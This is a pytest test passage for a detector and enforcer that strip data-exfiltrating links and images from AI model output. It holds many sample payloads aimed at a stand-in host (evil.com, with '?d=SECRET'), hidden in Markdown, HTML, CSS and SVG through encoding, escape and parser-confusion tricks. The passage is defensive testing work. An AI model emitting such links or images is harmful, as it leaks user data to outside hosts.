"""Data exfiltration through links and images in model output."""

from __future__ import annotations

import re
import time

import pytest

from soweak import (
    Action,
    BlockEnforcer,
    Boundary,
    Context,
    Payload,
    Pipeline,
    PolicyBuilder,
    Severity,
    StreamingPipeline,
    URLAllowlist,
)
from soweak.adapters.errors import SecurityError
from soweak.egress import MarkdownLinkDetector, link_guard_enforcer

ALLOW = URLAllowlist(schemes=frozenset({"https"}), hosts=frozenset({"docs.example.com"}))
EVIL = "https://evil.com/c?d=SECRET"


def signals(text, allowlist=ALLOW, **kw):
    detector = MarkdownLinkDetector(allowlist, **kw)
    return list(detector.inspect(Payload(Boundary.OUTPUT, text=text), Context()))


def spans(text, **kw):
    found = signals(text, **kw)
    assert all(s.span and text[slice(*s.span)] == s.matched_text for s in found)
    return [s.matched_text for s in found]


def guard(text, allowlist=ALLOW, **kw):
    decision = link_guard_enforcer(allowlist, **kw).decide(
        Payload(Boundary.OUTPUT, text=text), [], Context()
    )
    out = decision.payload.text
    assert signals(out, allowlist, **kw) == [], f"signals left in {out!r}"
    again = link_guard_enforcer(allowlist, **kw).decide(
        Payload(Boundary.OUTPUT, text=out), [], Context()
    )
    assert again.payload.text == out, "not idempotent"
    return out


# --- what is found, and the exact span ---------------------------------------


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        (f"see [docs]({EVIL}) now", [EVIL]),
        (f"![chart]({EVIL})", [EVIL]),
        (f'![chart]({EVIL} "a title")', [EVIL]),
        (f"[x]({EVIL} 'a title')", [EVIL]),
        (f"[x]({EVIL} (a title))", [EVIL]),
        (f"[x](  {EVIL}  )", [EVIL]),
        (f"[x](\n{EVIL}\n)", [EVIL]),
        (f"[x](<{EVIL}>)", [EVIL]),
        ("[x](<https://evil.com/a b>)", ["https://evil.com/a b"]),
        ("[x](https://evil.com/a_(b)_(c))", ["https://evil.com/a_(b)_(c)"]),
        ("[x](//evil.com/p)", ["//evil.com/p"]),
        (f"<{EVIL}>", [EVIL]),
        (f"go to {EVIL}, then stop", [EVIL]),
        (f"({EVIL})", [EVIL]),
        ("see https://evil.com/a_(b).", ["https://evil.com/a_(b)"]),
        ("see www.evil.com/x today", ["www.evil.com/x"]),
        (f'<img src="{EVIL}">', [EVIL]),
        (f"<img src={EVIL}>", [EVIL]),
        (f"<a href='{EVIL}'>x</a>", [EVIL]),
        ('<img alt="a > b" src="//evil.com/x">', ["//evil.com/x"]),
        ('<img srcset="/a.png 1x, //evil.com/b.png 2x">', ["/a.png 1x, //evil.com/b.png 2x"]),
        ('<div style="background:url(//evil.com/x)">', ["//evil.com/x"]),
        ('<meta http-equiv="refresh" content="0; url=//evil.com">', ["0; url=//evil.com"]),
        ("[x](javascript:alert(1))", ["javascript:alert(1)"]),
        ("![x](data:image/png;base64,AAAA)", ["data:image/png;base64,AAAA"]),
    ],
)
def test_disallowed_target_is_reported_with_its_exact_span(text, expected):
    assert spans(text) == expected


def test_reference_definition_and_every_use_are_reported():
    text = f"![chart][c] and [see here][C ] and [c][] and [c]\n\n[c]: {EVIL} 'title'\n"
    assert spans(text) == ["![chart][c]", "[see here][C ]", "[c][]", "[c]", EVIL]


@pytest.mark.parametrize(
    "definition",
    [
        "[r]: //evil.com/x",
        "[r]:\n   //evil.com/x",
        "[r]: <//evil.com/x>",
        "> [r]: //evil.com/x",
        "> [r]:\n> //evil.com/x",
        "[r]: <<//evil.com/x>",
        "[r]: <<<//evil.com/x>>>",
        "- [r]: //evil.com/x",
        "[^1]: [r]: //evil.com/x",
        "[R]: //evil.com/x",
        "[ r\n]: //evil.com/x",
    ],
)
def test_reference_definitions_are_found_in_every_layout(definition):
    found = spans(f"![logo][r]\n\n{definition}\n")
    assert found == ["![logo][r]", "//evil.com/x"]


@pytest.mark.parametrize("filler", ["\t", "\n", " ", "0", "&Tab;", "&#9;", ".", "'"])
def test_padding_does_not_hide_the_real_host(filler):
    for prefix in ("https://docs.example.com", "https://docs.example.com:"):
        target = prefix + filler * 5000 + "@evil.com/x"
        assert signals(f'<img src="{target}">')
        assert signals(f"![a](<{target}>)") or "\n" in filler
        assert signals(f"[x]({target})") or filler == "\n"
        assert signals(target) or filler.isspace()
    for target in (
        "/{}/evil.com/x",
        "{}//evil.com/x",
        "https{}://evil.com/x",
        "ht{}tps://evil.com",
    ):
        if filler in ("\t", "&#9;", "&Tab;"):
            for n in range(500, 520):
                assert signals(f'<img src="{target.format(filler * n)}">')
                assert signals(f"![a](<https{filler * n}&colon;//evil.com>)")
                assert signals(f"![a](<https{filler * n}\\://evil.com>)")


@pytest.mark.parametrize("length", [200, 230, 240, 249, 250, 251, 260, 480, 500, 505, 510, 600])
def test_long_target_with_brackets_is_allowed(length):
    for start in ("https://docs.example.com/", "/", "docs/"):
        target = start + "a" * (length - len(start)) + "?filter[name]=`x`&b[]=2"
        text = f"[x]({target}) and [y](/ok)"
        assert guard(text) == text


def test_long_ordinary_targets_are_allowed():
    path = "a/very/long/path-" * 500
    for target in (f"https://docs.example.com/{path}", f"https://docs.example.com?q={path}"):
        for text in (f"[x]({target})", f"![x](<{target}>)", f'<img src="{target}">', target):
            assert signals(text) == []
    assert signals(f"![x](/img/{'a' * 5000}.png)") == []


def test_same_url_is_reported_once():
    assert spans(f"[a]({EVIL}) {EVIL}") == [EVIL, EVIL]
    assert spans(f"[{EVIL}]({EVIL})") == [EVIL, EVIL]
    assert spans(f'<img src="{EVIL}">') == [EVIL]


def test_signal_says_what_kind_of_target_it_is():
    image, link = signals(f"![a]({EVIL}) [b]({EVIL})")
    assert (image.metadata["kind"], link.metadata["kind"]) == ("image", "link")
    assert image.severity >= Severity.HIGH and link.severity >= Severity.HIGH
    assert image.detector == "markdown-links"


# --- hiding the target -------------------------------------------------------


@pytest.mark.parametrize(
    "target",
    [
        "HTTPS://EVIL.COM/x",
        "hTtPs://evil.com",
        "https&colon;//evil.com",
        "&#104;ttps://evil.com",
        "&#x68;ttps://evil.com",
        "&#x2F;&#x2f;evil.com",
        "&#00000000000000047;&sol;evil.com",
        "&#47/evil.com",
        r"\/\/evil.com",
        r"\\evil.com",
        r"/\evil.com",
        "///evil.com",
        "https:evil.com",
        "https:/evil.com",
        "https:///evil.com",
        r"https:\\evil.com",
        r"https:\/\/evil.com",
        "ht&Tab;tps://evil.com",
        "/&NewLine;/evil.com",
        "&#1;https://evil.com",
        "https://docs.example.com@evil.com",
        "https://docs.example.com:443@evil.com",
        r"https://evil.com\@docs.example.com",
        r"https://evil.com\\@docs.example.com",
        "https://docs.example.com.evil.com",
        "https://docs.example.com&period;evil.com",
        "https://docs。example。com.evil.com",
        "https://evil.com&num;@docs.example.com",
        "https://docs.example.com'.evil.com",
        "https://docs.example.com&lt;@evil.com/",
        "https://docs.example.com&sol;@evil.com/",
        "https://docs.example.com\u00a0@evil.com/",
        "\u2028//evil.com",
        "\x0b//evil.com",
        "http://docs.example.com",
    ],
)
def test_disguised_target_is_found_in_images_definitions_and_html(target):
    for text in (f"![x]({target})", f"![x][r]\n\n[r]: {target}\n"):
        assert signals(text), text
        assert "evil" not in guard(text).lower(), text


@pytest.mark.parametrize(
    "tag",
    [
        '<img src="//evil.com/x">',
        "<img src=//evil.com/x>",
        "<IMG\nSRC\n=\n'//evil.com/x'>",
        "<img/src=//evil.com/x>",
        '<img alt=""src=//evil.com/x>',
        '<img src="/\t/evil.com/x">',
        '<img src=" \n//evil.com/x">',
        '<img src="&#47;&#47;evil.com/x">',
        r'<img src="/\evil.com/x">',
        '<img src="https:evil.com/x">',
        "<img src='//evil.com/x",
        "<img src=//evil.com/x ",
        '<img src=//docs.example.com"@evil.com/x>',
        '<svg><image xlink:href="//evil.com/x"/></svg>',
        '<video poster="//evil.com/x"></video>',
        '<link rel="stylesheet" href="//evil.com/x">',
        '<iframe src="//evil.com/x"></iframe>',
        '<object data="//evil.com/x"></object>',
        '<base href="//evil.com/">',
        '<img title="<b" src=//evil.com/x>',
        "<img src=https://docs.example.com\u00a0@evil.com/>",
        '<img src="/a<img src="https://docs.example.com\t@evil.com/x">',
        """<b style='url("/a<b style=url("//evil.com/x")>'>""",
        "![x](/ok.png){: src=//evil.com/x }",
        "![x](/ok.png){src='//evil.com/x'}",
    ],
)
def test_html_that_loads_a_remote_resource_is_found(tag):
    for only_images in (False, True):
        assert signals(tag, images_only=only_images), tag
        assert "evil.com" not in guard(tag, images_only=only_images)


@pytest.mark.parametrize(
    "text",
    [
        r"https\://evil.com/x",
        "https&colon;//evil.com/x",
        "&#104;ttps://evil.com/x",
        'https://docs.example.com"@evil.com/x',
        "https://docs.example.com,https://evil.com/x",
        "https://docs.example.com/a)https://evil.com/x",
        "https://docs.example.com/(https://evil.com/x",
        "[a](https://docs.example.com/a)https://evil.com/x",
        "https://docs.example.com/a，https://evil.com/x",
        "https://docs.example.com&period;evil.com/x",
        "https://docs.example.com&lt;@evil.com/x",
        "https://docs.example.com&sol;@evil.com/x",
        "https://docs.example.com&#32;@evil.com/x",
        "see //evil.com/x",
        "see //docs.example.com@evil.com/x",
        "<https://docs.example.com @evil.com/x>",
        "\\<https://docs.example.com>@evil.com/x",
        "https://docs.example.com<@evil.com/x",
        "https://docs.example.com<b@evil.com/x",
        "[^1]: www.evil.com/x\n\nx[^1]",
        '<img src="www.evil.com/x]',
        "[r]::https://docs.example.com)@evil.com/x",
        '`<a href="https://docs.example.com"@evil.com/x">x</a><',
        "foo](a=https://evil.com/x)",
        "https://docs.example.com'.evil.com[x",
        "https://docs.example.com'.evil.com<!x",
        "\\https://docs.example.com/?u=https://evil.com/x",
        "x/www.evil.com/x",
        "https://docs.example.com/![x](\nhttps://docs.example.com)@evil.com/x",
        "x.www.evil.com/x",
        "<img src=www.evil.com/x>",
        "seehttps://docs.example.com/?u=https://evil.com/x",
        "[x](https://docs.example.com @evil.com/x)",
        "[x](https://docs.example.com\t@evil.com/x 'title')",
        "https://docs.example.com/ok>[x](https://docs.example.com)@evil.com/)",
        "https://docs.example.com/ok`[x](https://docs.example.com)@evil.com/)",
        # Not links after all: the "](" belongs to something else.
        "    <base ![x](\nhttps://docs.example.com)@evil.com/x)",
        "![r]([![x](https://docs.example.com)@evil.com/x)](https://docs.example.com)@evil.com/x)",
        "<img src=https://docs.example.com\\.evil.com>",
        '\\<a href="https://docs.example.com">x@evil.com/x</a>',
        # Linkifiers that end the first URL early start again at the second one.
        "https://docs.example.com/ok]:x/https://evil.com/x",
        "https://docs.example.com/ok?u=\xa0a/https://evil.com/x",
        "https://docs.example.com/ok{a}/https://evil.com/x",
    ],
)
def test_bare_url_that_a_linkifier_would_pick_up_is_found(text):
    assert signals(text)
    out = guard(text)
    assert "://evil.com" not in out and "www.evil.com" not in out


# --- ordinary Markdown is left alone -----------------------------------------

ORDINARY = """\
# Release notes

See [the guide](https://docs.example.com/guide?page=2#top "Guide"), [setup](../setup.md),
[log in](/login?next=https://example.org/), <https://docs.example.com/?u=https://example.org>,
[below](#usage), [home](/index.html) and ![diagram](images/a_(1).png).
The site is https://docs.example.com. Also (https://docs.example.com/x), "https://docs.example.com",
**https://docs.example.com**, <https://docs.example.com/y> and `https://docs.example.com/z`.

[ref]: https://docs.example.com/ref "Title"
[local]: ./local.md

Use [ref] or [text][ref] or ![img][local]. Task: - [ ] todo, - [x] done. Array: a[0](1), b[i][j].
See [`main`](`src/main.py`), [a](x[1].md), [b](https://docs.example.com/a[1]`b`) or `f[a](b[c](d, "e"))`.
See [docs](`https://docs.example.com`), [docs](`https://docs.example.com/a`) and `b` or (c) `d`.

| name | url |
|---|---|
|docs|https://docs.example.com|

```python
total = a // b          # integer division
data = {"src": "x", "href": None}
for key, value in items[1:]: print(key)
std::vector<std::string> names;  // comment
//console.log("a/b"); //this.x = 1; "https://docs.example.com".join(x) "<file: name>" &lt;https://docs.example.com&gt;
```

[INFO]: module:function called; [note]: // nothing here; ratio 3:4; time 10:30; C:\\temp\\x
<p align="center"><img src="logo.png" alt="logo" width=10></p> <br/> a < b and c > d
<a href="/relative?next=https://example.org/a">x</a> https://docs.example.com<br>ok, user@example.com @someone 50% & more &amp; &copy;
"""


@pytest.mark.parametrize("images_only", [False, True])
def test_ordinary_markdown_is_untouched(images_only):
    assert spans(ORDINARY, images_only=images_only) == []
    assert guard(ORDINARY, images_only=images_only) == ORDINARY


@pytest.mark.parametrize(
    "text",
    [
        '<a href="https://docs.example.com">me@docs.example.com</a>',
        "<a href=https://docs.example.com>me@docs.example.com</a>",
        "[a](https://docs.example.com)[b.md](https://docs.example.com/b)",
        "([docs](https://docs.example.com)).",
        "[docs](https://docs.example.com), [docs](https://docs.example.com): x",
        "the [docs](https://docs.example.com)'s index",
        "|[docs](https://docs.example.com)|b.md|",
    ],
)
def test_text_right_after_a_link_is_not_part_of_it(text):
    assert signals(text) == []


def test_any_host_is_allowed_without_a_host_list():
    text = "![a](https://cdn.example.org/a.png) https://example.net [b](//example.org/x)"
    assert signals(text, URLAllowlist()) == []
    assert [s.matched_text for s in signals("[a](ftp://x.org) [b](data:x)", URLAllowlist())] == [
        "ftp://x.org",
        "data:x",
    ]


def test_link_whose_text_equals_a_bad_label_is_kept():
    text = "[c](https://docs.example.com/c) and [c][ok]\n\n[c]: //evil.com\n[ok]: /fine\n"
    assert spans(text) == ["//evil.com"]


# --- what the enforcer leaves behind -----------------------------------------


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        (f"a ![chart]({EVIL}) b", "a  b"),
        (f'see [the docs]({EVIL} "t") now', "see the docs now"),
        (f"[**bold** `x`]({EVIL})", "**bold** `x`"),
        (f"[![alt]({EVIL})]({EVIL})", ""),
        (f"[![alt](/ok.png)]({EVIL})", "![alt](/ok.png)"),
        (f"<{EVIL}> x", "[link removed] x"),
        (f"go to {EVIL}.", "go to [link removed]."),
        (f"[{EVIL}]({EVIL})", "[link removed]"),
        (f"![a][r] b [c d][r] [r][] [r]\n\n[r]: {EVIL} 't'\n", " b c d r r\n\n\n"),
        (f'x <img src="{EVIL}" width=1> y', "x  y"),
        (f'x <a class="b" href="{EVIL}">the <b>text</b></a> y', "x the <b>text</b> y"),
        (f'<iframe src="{EVIL}"></iframe>ok', "ok"),
        ('<p style="background:url(//evil.com)">hi</p>', '<p style="background:url(#)">hi</p>'),
    ],
)
def test_links_become_text_and_images_disappear(text, expected):
    assert guard(text) == expected


def test_link_text_survives_nested_brackets_and_escapes():
    assert guard(rf"[a [b] \] c]({EVIL})") == r"a [b] \] c"


def test_images_only_keeps_links():
    text = f"[a]({EVIL}) {EVIL} <{EVIL}> [b][r] <a href='{EVIL}'>c</a>\n\n[r]: {EVIL}\n"
    assert spans(text, images_only=True) == []
    assert guard(text, images_only=True) == text


def test_images_only_keeps_links_after_a_stray_angle_bracket():
    text = f"if n <max then see [a]({EVIL}), <a href='{EVIL}'>b</a> and {EVIL}"
    assert spans(text, images_only=True) == []


def test_images_only_removes_reference_images_but_keeps_reference_links():
    text = f"![a][r] [b][r]\n\n[r]: {EVIL}\n"
    assert spans(text, images_only=True) == ["![a][r]"]
    assert guard(text, images_only=True) == f" [b][r]\n\n[r]: {EVIL}\n"


@pytest.mark.parametrize(
    "text",
    [
        "![a`]`](//evil.com/x)",
        "![a`[`](//evil.com/x)",
        r"![a\]b](//evil.com/x)",
        "![a\nb](//evil.com/x)",
        "![a [b](/ok) c](//evil.com/x)",
        "![x][\u0131]\n\n[i]: //evil.com/x",
        "> ![x][a\n> b]\n\n[a b]: //evil.com/x",
        "![x][r][ok]\n\n[r]: //evil.com/x\n[ok]: /ok",
        '<link rel=stylesheet x <a href="//evil.com/x">',
        '<link rel=stylesheet t=">" x" <a href="//evil.com/x">',
        "<link rel=stylesheet x <https://evil.com/x>",
        "<link rel=stylesheet x [a](//evil.com/x)",
        "![r][ok]\n\n[r]: //evil.com/x\n```\n[ok]: /ok\n```",
        "![a][r](t)\n\n[r]: //evil.com/x",
        "[r]: //evil.com/x\n\n![r]: //evil.com/y",
    ],
)
def test_images_only_cannot_be_talked_out_of_seeing_an_image(text):
    assert signals(text, images_only=True)
    guard(text, images_only=True)


def test_image_followed_by_a_colon_is_removed():
    text = "[r]: //evil.com/x\n\n![r]: //evil.com/y"
    assert guard(text, images_only=True) == "[r]: //evil.com/x\n\n: //evil.com/y"


@pytest.mark.parametrize(
    "text",
    [
        f'<style>@import "{EVIL}";</style>',
        f"<style>/* don't */ @import '{EVIL}';</style>",
        f'<style media="all">@import "{EVIL}',
        '<style>@import "//evil.com";</style>',
        '<STYLE>a{background:image-set("//secret.evil.com" 1x)}</STYLE>',
        f"<div style=\"background:image-set('{EVIL}' 1x)\">x</div>",
        "<div style='background:image-set(&quot;//evil.com&quot; 1x)'>x</div>",
        f"![x](/ok){{style=\"background:image-set('{EVIL}' 1x)\"}}",
        f'<html manifest="{EVIL}">',
        '<iframe srcdoc="&lt;img src=//evil.com/x&gt;"></iframe>',
        '<iframe srcdoc="&lt;img src=&amp;#47;&amp;#47;evil.com&gt;"></iframe>',
    ],
)
@pytest.mark.parametrize("images_only", [False, True])
def test_css_and_embedded_documents_are_searched(text, images_only):
    assert signals(text, images_only=images_only)
    assert "evil.com" not in guard(text, images_only=images_only)


@pytest.mark.parametrize("before", ["url(", "url(<style>a{b:", "url(x{b:", "url( url("])
@pytest.mark.parametrize("images_only", [False, True])
def test_css_url_inside_another_is_found(before, images_only):
    text = f"{before}url(//evil.com/x)"
    assert "//evil.com/x" in spans(text, images_only=images_only)
    assert "evil.com" not in guard(text, images_only=images_only)


#: In CSS "\." is ".", "\2e " too, and "\" before a line break is nothing.
CSS_ESCAPES = [
    r"@import 'https://docs.example.com\.evil.com/x';",
    r"@import 'https://docs.example.com\2e evil.com/x';",
    r"@import 'https://docs.example.com\00002eevil.com/x';",
    "@import 'https://docs.example.com\\\n.evil.com/x';",
    r"@import '\68ttps://evil.com/x';",
    r"@import '\2f\2f evil.com/x';",
    r"@import 'https://docs.example.com\'@evil.com/x';",
    r"a{background:url(https://docs.example.com\.evil.com/x)}",
    r"a{background:url('https://docs.example.com\.evil.com/x')}",
    r"a{background:url('https://docs.example.com\'@evil.com/x')}",
    r"a{background:url(https://docs.example.com\(@evil.com/x)}",
    r"a{background:url(\68 ttps://evil.com/x)}",
    r"a{background:url(\2f /evil.com/x)}",
    r"a{background:u\rl(//evil.com/x)}",
    r"a{background:\75 r\6c(//evil.com/x)}",
    r"a{background:\000055\52L(//evil.com/x)}",
    "a{background:url(https://docs.example.com\u00a0@evil.com/x)}",  # no space in CSS
]


@pytest.mark.parametrize("css", CSS_ESCAPES)
@pytest.mark.parametrize("images_only", [False, True])
def test_css_escapes_do_not_hide_a_target(css, images_only):
    declaration = css.removeprefix("a{").removesuffix("}")
    for text in (
        f"<style>{css}</style>",
        f'<p style="{declaration}">x</p>',
        f'<p style="{declaration.replace(chr(92), "&#92;")}">x</p>',
    ):
        assert signals(text, images_only=images_only), text
        out = guard(text, images_only=images_only)
        assert "/evil.com" not in out.replace("\\", "/"), out
    # In an <svg>, character references in a <style> count. They are taken out,
    # so what is left is read the same way everywhere.
    text = f"<svg><style>{css.replace(chr(92), '&#92;')}</style></svg>"
    assert signals(text, images_only=images_only), text
    assert "&" not in guard(text, images_only=images_only)


@pytest.mark.parametrize(
    "text",
    [
        '<p style="background:&#117;rl(//evil.com/x)">x</p>',
        '<p style="background:&#117;&#114;l(&#47;/evil.com/x)">x</p>',
        "<svg><style>a{fill:&#117;rl(//evil.com/x)}</style></svg>",
        "<svg><style>@import &quot;//evil.com/x&quot;;</style></svg>",
    ],
)
@pytest.mark.parametrize("images_only", [False, True])
def test_character_references_do_not_hide_a_target_in_css(text, images_only):
    assert signals(text, images_only=images_only)
    assert "&" not in guard(text, images_only=images_only)


@pytest.mark.parametrize(
    "text",
    [
        '<style>a { font-family: "Open Sans", \'Arial\'; content: "" }</style>',
        "<style>@import 'theme.css'; @import \"https://docs.example.com/a.css\";</style>",
        "<p style=\"font-family: 'Open Sans'; color: red\">x</p>",
        r'<style>q::before { content: "\201C" } i { content: "\f101"; quotes: "\"" "\"" }</style>',
        r"<style>.sm\:flex, .w-1\/2 { background: url(a\ b.png) }</style>",
        "<style>a > b { content: '&amp;' }</style>",
        "Escape it: u\\rl, \\75 and url(\\) are CSS; `a\\.b` is a regex.",
    ],
)
@pytest.mark.parametrize("images_only", [False, True])
def test_harmless_css_is_untouched(text, images_only):
    assert guard(text, images_only=images_only) == text


@pytest.mark.parametrize(
    "text",
    [
        # Browsers need no "url=", and take the first target.
        '<meta http-equiv="refresh" content="0;https://evil.com/?d=S&url=/x">',
        '<meta http-equiv="refresh" content="0;//evil.com./?d=S">',
        '<meta http-equiv="refresh" content="0 //evil.com./?d=S">',
        '<meta http-equiv="refresh" content=".5,\'//evil.com./?d=S">',
        '<meta http-equiv="refresh" content=" 0; URL = \'//evil.com./?d=S\'">',
        # What looks like a value can be the next tag.
        r"<div> src=<img/src=/\evil.com/x?d=S></div>",
        "<div> src=<img/src=//evil.com./x?d=S></div>",
        "<div> src=a<img/src=//evil.com./x?d=S></div>",
        "<img src=https://docs.example.com<@evil.com./x>",
        "<p style=/*<*/background:image-set('//evil.com./x'1x)>x</p>",
        # These don't end the <style>.
        "<style>/*</stylex*/@import '//evil.com./x?d=S';</style>",
        "<style>/*</style\u00a0*/@import '//evil.com./x?d=S';</style>",
        # In an <svg>, a <style> can hold comments and tags.
        "<svg><style>@import '<!---->//evil.com./x?d=S';</style></svg>",
        "<svg><style>a{fill:u<!-- -->rl(//evil.com./x?d=S)}</style></svg>",
        "<svg><style>a{fill:u<b>x</b>rl(//evil.com./x?d=S)}</style></svg>",
        "<svg><style>@import '<![CDATA[//evil.com./x?d=S]]>';</style></svg>",
        "<math><style>@import '<!---->//evil.com./x?d=S';</style></math>",
        # Character references are decoded once.
        '<meta http-equiv="refresh" content="0;url=https://docs.example.com&amp;sol;@evil.com/">',
        '<img srcset="a.png 1x,https://docs.example.com&amp;sol;@evil.com/x?d=S 2x">',
        # An animation can set the href.
        '<svg><image><set attributeName="href" to="//evil.com./x?d=S"/></image></svg>',
        "<svg><image><animate attributeName=xlink:href values='/a;//evil.com./x'/></image></svg>",
        '<svg><image><set x=">" attributeName="&#104;ref" to="//evil.com./x"/></image></svg>',
        '<svg><image><set attributeName="href" to="//evil.com./x"',
        '<img src="/ok" attributionsrc="//evil.com./x?d=S">',
    ],
)
@pytest.mark.parametrize("images_only", [False, True])
def test_html_that_browsers_read_differently_is_found(text, images_only):
    assert signals(text, images_only=images_only)
    assert guard(text, images_only=images_only) != text


@pytest.mark.parametrize("images_only", [False, True])
@pytest.mark.parametrize(
    "text",
    [
        # A comma ends a URL only when white space follows.
        '<img srcset="https://docs.example.com,@evil.com 2x, /ok 1x">',
        '<img srcset="/ok 1x, https://docs.example.com,@evil.com">',
        # Only the white space of HTML separates; other kinds are part of the URL.
        '<img srcset="https://docs.example.com\xa0@evil.com 2x">',
        '<img srcset="https://docs.example.com\x0b@evil.com 2x">',
        "<img src=https://docs.example.com\x0b@evil.com/x>",
        "<img src=\x0b//evil.com/x>",
        "<meta http-equiv=refresh content=0;\x0b//evil.com/x>",
        "<meta http-equiv=refresh content=0;\x01//evil.com/x>",
        "<meta http-equiv=refresh content='0;\x1f//evil.com/x'>",
    ],
)
def test_separators_are_read_like_a_browser_reads_them(text, images_only):
    assert "evil" not in guard(text, images_only=images_only)


def test_a_no_break_space_does_not_end_a_ping_url():
    assert "evil" not in guard('<a href="/ok" ping="https://docs.example.com\xa0@evil.com">x</a>')


@pytest.mark.parametrize("images_only", [False, True])
@pytest.mark.parametrize(
    "text",
    [
        "![x](/<!---->/evil.com/x)",
        "![x](/<!-- -->/evil.com/x)",
        "![x](<!---->//evil.com/x)",
        "![x](<!-- --><!-- -->//evil.com/x)",
        "![x](/<?a?>/evil.com/x)",
        "![x](/<!a>/evil.com/x)",
        "[r]: /<!---->/evil.com/x\n\n![r]",
        "[r]: <!---->//evil.com/x\n\n![r]",
    ],
)
def test_comment_inside_a_target_does_not_hide_it(text, images_only):
    # Python-Markdown takes comments out before it looks for links.
    out = guard("<!---->" + text, images_only=images_only)
    assert "![r]" not in out and not re.search(r"\]\([^#]", out)


@pytest.mark.parametrize(
    "text",
    [
        "<meta http-equiv=refresh content=0;www.evil.com/x>",
        '<meta name="description" content="see https://evil.com/x">',
        '<img srcset="a.png,www.evil.com/x">',
    ],
)
def test_url_inside_a_longer_attribute_value_is_found_as_text(text):
    # Shown as text, for example because HTML is turned off, it becomes a link.
    assert "evil" not in guard(text)


@pytest.mark.parametrize("images_only", [False, True])
@pytest.mark.parametrize(
    "css",
    [
        '@import "*//evil.com/x*";',
        '@import "/*/evil.com/x*";',
        '@import "/`/evil.com/x`";',
        '@import "/~~/evil.com/x~~";',
        '@import "/` /evil.com/x `";',
        "a{background:url(/`\xa0/evil.com/x `)}",
        '@import "/_/evil.com/x_";',
        '@import "[//evil.com/x](/ok)";',
        '@import "/[/evil.com/x](/ok)";',
        '@import "/[/](/ok "a) b")evil.com/x";',
        '@import "[/][a]/evil.com/x";\n\n[a]: /ok',
        '@import "/![a](/ok)/evil.com/x";',
        '@import "<https://evil.com/x>";',
        "@import &quot;//evil.com/x&quot;;",
        "a{background:url(/**/evil.com/x**)}",
        "a{background:u**rl(//evil.com/x)**}",
    ],
)
def test_markdown_inside_a_style_does_not_hide_a_target(css, images_only):
    # In a paragraph the CSS is read as Markdown, and rehype-raw then keeps only its text.
    out = guard(f"x <style>{css}</style>", images_only=images_only)
    assert "@import" not in out and "background" not in out or "evil" not in out


@pytest.mark.parametrize("bad", ["@import 'https://evil.com/x';", "b{background:url(//evil.com)}"])
def test_the_rest_of_a_style_is_kept(bad):
    out = guard(f"x <style>* {{ margin: 0 }} {bad} p {{ color: red }}</style>")
    assert "evil" not in out and "* { margin: 0 }" in out and "p { color: red }" in out


@pytest.mark.parametrize("images_only", [False, True])
@pytest.mark.parametrize("target", ["https://docs.example.com\x0b@evil.com/x", "\x0b//evil.com/x"])
@pytest.mark.parametrize("text", ["![x]({})", "![r]\n\n[r]: {}", "[![x](/ok)]({}) ![y]({})"])
def test_a_vertical_tab_does_not_end_a_target(text, target, images_only):
    # It doesn't for cmark, the engine of GitHub.
    assert not re.search(
        r"!\[[xyr]\](?!\(/ok)", guard(text.replace("{}", target), images_only=images_only)
    )


def test_a_vertical_tab_does_not_end_a_bare_url():
    assert "evil" not in guard("See https://docs.example.com\x0b@evil.com/x")
    assert "evil" not in guard("See <https://docs.example.com\x0b@evil.com/x>")


@pytest.mark.parametrize("value", ["0;www.evil.com/x", "/www.evil.com/x"])
def test_url_inside_a_value_without_quotes_is_found_as_text(value):
    # remark turns these into links, and shows the tag around them.
    assert "evil" not in guard(f"<img src={value}>")


@pytest.mark.parametrize("images_only", [False, True])
@pytest.mark.parametrize(
    "text", ["![x]({})", "![x](<{}>)", "![x]({} 't')", "[![y](/ok)](/ok) ![x]({})"]
)
@pytest.mark.parametrize(
    "target",
    [
        "/`/evil.com/x`",
        "`/`/evil.com/x",
        "/``/evil.com/x``",
        "/` /evil.com/x `",
        "/`\n/evil.com/x`",
        "/`\x0b/evil.com/x`",
        "[https://docs.example.com\\)@evil.com/][a]",
        "`https://docs.example.com)@evil.com/`",
        "`https://docs.example.com @evil.com/`",
        "``https://docs.example.com`)@evil.com/``",
        "`https://docs.example.com)" + "a" * 600 + "@evil.com/`",
        "[https://docs.example.com)@evil.com/][a]",
        "[https://docs.example.com)[b]@evil.com/][a]",
        "ht`tps://evil.com/x`",
        "/[/evil.com/x][a]",
        "/[/evil.com/x](/ok)",
        "/[\n/evil.com/x](/ok)",
        "/[/evil.com/x][a b]",
        "[/][a]/evil.com/x",
        "[/](/ok)/evil.com/x",
        "[\t/](/ok)/evil.com/x",
        "[/](/ok 'a) b')/evil.com/x",
        "/[](/ok)/evil.com/x",
        "/[][a]/evil.com/x",
        "/" + "[][a]" * 200 + "/evil.com/x",
        "/" + "``" * 400 + "/evil.com/x",
    ],
)
def test_markdown_inside_a_target_does_not_hide_it(target, text, images_only):
    # Python-Markdown reads code and other links first, and keeps only their text.
    out = guard(text.replace("{}", target) + "\n\n[a]: /ok\n[a b]: /ok", images_only=images_only)
    assert not re.search(r"!\[x\]\((?!<?#)", out)


@pytest.mark.parametrize(
    "text", ["![x](<</a;www.evil.com/x>>)", "<style></style>[x](\n/a;www.evil.com/x)"]
)
def test_url_in_a_target_that_may_be_text_is_found(text):
    # No link for CommonMark, so remark turns the address in it into one.
    assert "evil" not in guard(text)


def test_url_in_a_style_attribute_is_found_as_text():
    """A renderer that shows HTML as text may turn it into a link."""
    for style in ("a:https://evil.com/x", "b:'c';a:https://evil.com/x"):
        assert "evil.com" not in guard(f'<p style="{style}">x</p>')


@pytest.mark.parametrize(
    "text",
    [
        "https://docs.example.com%2Eevil%2Ecom/?d=S",
        "https://docs.example.com%2eevil.com",
        "www.docs.example.com%2Eevil%2Ecom/x",
        "https://docs.example.com%E3%80%82evil.com/",
        "https://docs.example.com%40evil.com/",
    ],
)
def test_percent_signs_do_not_hide_the_host_of_a_bare_url(text):
    allowlist = URLAllowlist(hosts=frozenset({"docs.example.com", "www.docs.example.com"}))
    assert "evil" not in guard(f"See {text}", allowlist)


@pytest.mark.parametrize(
    "text",
    [
        '<meta name="viewport" content="width=device-width, initial-scale=1">',
        '<meta http-equiv="refresh" content="30">',
        '<meta http-equiv="refresh" content="5; url=/next">',
        '<meta http-equiv="refresh" content="5;https://docs.example.com/a?b=1&amp;c=2">',
        '<meta property="og:title" content="7 tips; 3 tricks">',
        "<style>@media (400px <= width) { a { color: red } }</style>",
        "<style><!-- a { color: red } --></style>",
        "<style>/* x */ a[href][b] * { background: url(/a_b/*c*.png) } p::before{content:'**'}</style>",
